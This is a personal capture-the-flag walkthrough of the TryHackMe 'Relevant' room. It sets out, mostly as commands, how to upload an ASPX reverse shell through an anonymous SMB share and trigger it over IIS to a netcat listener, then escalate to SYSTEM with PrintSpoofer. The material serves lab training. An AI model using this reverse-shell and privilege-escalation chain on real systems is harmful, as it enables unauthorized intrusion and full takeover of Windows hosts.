---
date: 2023-12-22
modified: 2023-12-22
description: These notes are from a challenge I did @tryhackme called relevant.
tags:
- Tech
- Security
---

# Relevant

These notes are from a challenge I did @[tryhackme](https://tryhackme.com) called [relevant](https://tryhackme.com/room/relevant).

## Flag 1

These are historical lab addresses. Replace the target and attacker VPN addresses together. On the attacker machine, set `shell.aspx` to the attacker address and callback port **8888**:

``` sh
git clone https://github.com/borjmz/aspx-reverse-shell
cd aspx-reverse-shell
ifconfig
nano shell.aspx ## add IP from attack machine and port 8888
smbclient '//10.10.96.94/nt4wrksv' -N -U ''
```

At the SMB client prompt, upload the file:

``` text
put shell.aspx
exit
```

Start the matching listener in a separate attacker terminal, then request the uploaded file through IIS on port **49663**. SMB provides the writable share; HTTP triggers ASPX execution:

``` sh
nc -lvnp 8888
```

``` sh
firefox http://10.10.96.94:49663/nt4wrksv/shell.aspx
```

In the resulting target CMD shell:

``` bat
more C:\Users\Bob\Desktop\user.txt
```

## Flag 2

Check `whoami /priv` in the target shell for **SeImpersonatePrivilege** and inspect `%PROCESSOR_ARCHITECTURE%` (also `%PROCESSOR_ARCHITEW6432%` for a 32-bit process on 64-bit Windows). [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) requires that privilege and a usable Print Spooler; its binary architecture must match the environment. The repository is archived, and this walkthrough uses its historical v1.0 release.

On the attacker:

``` sh
wget https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe
smbclient '//10.10.96.94/nt4wrksv' -N -U ''
```

At the SMB prompt:

``` text
put PrintSpoofer64.exe
exit
```

Back in target CMD, `-i -c cmd` requests an interactive SYSTEM shell:

``` bat
cd /d C:\inetpub\wwwroot\nt4wrksv
PrintSpoofer64.exe -i -c cmd
whoami
more C:\Users\Administrator\Desktop\root.txt
```
